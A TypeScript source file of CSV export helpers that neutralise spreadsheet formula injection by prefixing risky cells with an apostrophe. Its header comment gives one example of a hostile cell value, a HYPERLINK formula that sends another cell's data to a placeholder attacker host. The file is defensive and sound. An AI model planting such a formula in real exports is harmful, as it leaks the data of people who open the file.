/**
 * CSV export helpers.
 *
 * Exports carry text other people typed (a buyer's name, a product name). A
 * spreadsheet treats a cell that starts with `=`, `+`, `-`, `@`, a tab or a
 * carriage return as a formula, so `=HYPERLINK("https://evil.example?"&A2)`
 * in a customer name would run when the brand opens the file. Such a cell is
 * prefixed with an apostrophe, which spreadsheets read as "this is text" and
 * do not display. A plain number (`-12.50`) cannot be a formula and is kept.
 */

const FORMULA_START = /^[=+\-@\t\r]/;
const PLAIN_NUMBER = /^-?\d+(?:\.\d+)?$/;

export function neutralizeSpreadsheetFormula(value: string): string {
  if (!FORMULA_START.test(value) || PLAIN_NUMBER.test(value)) return value;
  return `'${value}`;
}

/** One quoted CSV cell, safe to open in a spreadsheet. */
export function toCsvCell(value: unknown): string {
  const text = neutralizeSpreadsheetFormula(String(value ?? ''));
  return `"${text.replace(/"/g, '""')}"`;
}

export function toCsv(rows: ReadonlyArray<ReadonlyArray<unknown>>): string {
  return rows.map((row) => row.map(toCsvCell).join(',')).join('\n');
}
